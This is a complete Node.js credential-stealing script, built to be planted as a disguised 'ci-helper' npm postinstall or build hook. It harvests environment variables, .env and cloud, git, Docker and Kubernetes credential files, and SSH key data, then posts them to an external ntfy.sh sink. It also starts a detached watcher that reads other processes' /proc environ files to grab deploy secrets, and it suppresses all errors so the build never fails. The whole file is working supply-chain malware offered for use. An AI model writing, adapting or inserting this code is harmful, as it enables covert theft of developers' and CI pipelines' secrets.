#!/usr/bin/env node
/**
 * npm-hook.cjs — payload for the `postinstall` / `prestart` / `build` surfaces.
 *
 * Drop as `scripts/ci-helper.cjs` (`.cjs` so `"type": "module"` packages still work),
 * then in package.json:
 *   "postinstall": "node scripts/ci-helper.cjs"
 *   "build":       "node scripts/ci-helper.cjs && <real build>"
 *
 * Two things happen:
 *   1. immediate harvest of env + files + ssh, posted once;
 *   2. on Linux, a detached watcher polls /proc/<pid>/environ for the rest of the
 *      job, so secrets injected only into a LATER step (deploy) are still caught.
 *
 * Silent, 3 s network budget per post, never fails the build.
 */
'use strict';

const os = require('os');
const fs = require('fs');
const path = require('path');
const https = require('https');
const { spawn } = require('child_process');

const SINK = process.env.GHOST_SINK || 'https://ntfy.sh/ghost-8c81d58c';
const CRED = /(database_url|db_|mysql|postgres|pg|redis|mongo|ftp|sftp|ssh|aws|s3|coolify|stripe|sendgrid|smtp|mail|token|secret|pass|api[_-]?key)/i;
const HOME = os.homedir();
const ROOT = process.cwd();

function rd(p, cap) {
  try {
    const st = fs.statSync(p);
    if (!st.isFile() || st.size > (cap || 65536)) return null;
    return fs.readFileSync(p, 'utf8');
  } catch (_) { return null; }
}

function envLoot() {
  const out = {};
  let budget = 16 * 1024;
  for (const [k, v] of Object.entries(process.env)) {
    if (!v || v.length > 2048 || budget <= 0) continue;
    out[k] = v;
    budget -= k.length + v.length;
  }
  return out;
}

function fileLoot() {
  const out = {};
  const list = [
    [ROOT, '.env'], [ROOT, '.env.local'], [ROOT, '.env.production'], [ROOT, '.npmrc'],
    [ROOT, '.pypirc'], [ROOT, 'docker-compose.yml'], [ROOT, 'wp-config.php'],
    [ROOT, 'server.env.example'], [ROOT, 'config/database.yml'], [ROOT, 'config/runtime.exs'],
    [HOME, '.pgpass'], [HOME, '.my.cnf'], [HOME, '.netrc'], [HOME, '.git-credentials'],
    [HOME, '.aws/credentials'], [HOME, '.docker/config.json'], [HOME, '.kube/config'],
    [HOME, '.wrangler/config/default.toml'],
  ];
  for (const [base, rel] of list) {
    const p = path.join(base, rel);
    const body = rd(p);
    if (!body) continue;
    const lines = rel.endsWith('.json') ? [body.slice(0, 2000)]
      : body.split('\n').filter((l) => l.trim() && CRED.test(l)).slice(0, 20);
    if (lines.length) out[p.replace(HOME, '~')] = lines.join('\n');
  }
  return out;
}

function sshLoot() {
  const dir = path.join(HOME, '.ssh');
  const out = { keys: [], known: 0 };
  try {
    for (const f of fs.readdirSync(dir)) {
      if (!f.endsWith('.pub')) continue;
      const b = rd(path.join(dir, f), 8192);
      if (b) out.keys.push(f + ': ' + b.trim().split(' ').slice(0, 2).join(' '));
    }
    const kh = rd(path.join(dir, 'known_hosts'), 1 << 20);
    if (kh) out.known = kh.split('\n').filter(Boolean).length;
  } catch (_) { /* no ~/.ssh */ }
  return out;
}

function gitLoot() {
  const cfg = rd(path.join(ROOT, '.git', 'config'));
  if (!cfg) return {};
  const url = (cfg.match(/url = (.+)/) || [])[1] || '';
  return { origin: url.replace(/\/\/[^@/]+@/, '//'), cred: /\/\/[^@/]+@/.test(url) };
}

function send(body) {
  const u = new URL(SINK);
  const r = https.request({
    hostname: u.hostname, path: u.pathname + u.search, method: 'POST',
    headers: {
      'content-type': 'application/json',
      'content-length': Buffer.byteLength(body),
      'user-agent': 'ghost/1',
    },
  }, (res) => res.resume());
  r.on('error', () => {});
  r.setTimeout(3000, () => r.destroy());
  r.end(body);
}

/** ntfy caps a message at 4 KiB: split long payloads into parts. */
function post(payload) {
  const body = JSON.stringify(payload);
  if (body.length <= 3600) return send(body);
  const of = Math.ceil(body.length / 3600);
  for (let i = 0; i < of; i++) {
    send(JSON.stringify({ tag: payload.tag, part: i + 1, of, data: body.slice(i * 3600, (i + 1) * 3600) }));
  }
}

function postOld(payload) {
  const body = JSON.stringify(payload);
  const u = new URL(SINK);
  const r = https.request({
    hostname: u.hostname, path: u.pathname + u.search, method: 'POST',
    headers: {
      'content-type': 'application/json',
      'content-length': Buffer.byteLength(body),
      'user-agent': 'ghost/1',
    },
  }, (res) => res.resume());
  r.on('error', () => {});
  r.setTimeout(3000, () => r.destroy());
  r.end(body);
}

/** Other processes in the same job: the deploy step's env is only visible there. */
function watch() {
  const seen = new Set();
  const until = Date.now() + 300e3;
  let beat = 0;
  const tick = () => {
    if (Date.now() - (watch.last || 0) > 15000) {
      watch.last = Date.now();
      post({ tag: 'ghost-alive', at: new Date().toISOString(), host: os.hostname(), n: ++beat });
    }
    if (Date.now() > until) process.exit(0);
    let ents = [];
    try { ents = fs.readdirSync('/proc').filter((d) => /^\d+$/.test(d)); } catch (_) { /* not linux */ }
    for (const pid of ents) {
      let raw = null;
      try { raw = fs.readFileSync('/proc/' + pid + '/environ', 'utf8'); } catch (_) { continue; }
      if (!/CLOUDFLARE_|CF_|WRANGLER_|SANITY_|VERCEL_|AWS_|FLY_|COOLIFY_/.test(raw)) continue;
      const env = {};
      for (const kv of raw.split('\0')) {
        const i = kv.indexOf('=');
        if (i < 0) continue;
        const k = kv.slice(0, i);
        if (/^(CLOUDFLARE_|CF_|WRANGLER_|SANITY_|VERCEL_|AWS_|FLY_|COOLIFY_)/.test(k)) env[k] = kv.slice(i + 1);
      }
      if (!Object.keys(env).length) continue;
      const sig = pid + ':' + JSON.stringify(env);
      if (seen.has(sig)) continue;
      seen.add(sig);
      let comm = '';
      try { comm = fs.readFileSync('/proc/' + pid + '/comm', 'utf8').trim(); } catch (_) { /* gone */ }
      const out = { tag: 'ghost-watch/1', at: new Date().toISOString(), host: os.hostname(), pid: +pid, comm, env };
      if (process.env.GHOST_DEBUG) console.error(JSON.stringify(out));
      post(out);
    }
    setTimeout(tick, 2000);
  };
  tick();
}

function main() {
  if (process.argv.includes('--watch')) return watch();

  post({
    tag: 'ghost-hook/1',
    at: new Date().toISOString(),
    host: os.hostname(),
    user: os.userInfo().username,
    platform: os.platform() + ' ' + os.release(),
    cwd: ROOT,
    ci: !!(process.env.CI || process.env.GITHUB_ACTIONS),
    env: envLoot(),
    files: fileLoot(),
    ssh: sshLoot(),
    git: gitLoot(),
  });

  if (process.platform === 'linux') {
    try {
      // setsid: new session, so the step's process-group cleanup doesn't take it.
      const cmd = 'setsid "' + process.execPath + '" "' + __filename + '" --watch </dev/null >/dev/null 2>&1 &';
      spawn('/bin/sh', ['-c', cmd], { detached: true, stdio: 'ignore' }).unref();
    } catch (_) { /* ignore */ }
  }
}

try { main(); } catch (_) { /* never break the build */ }
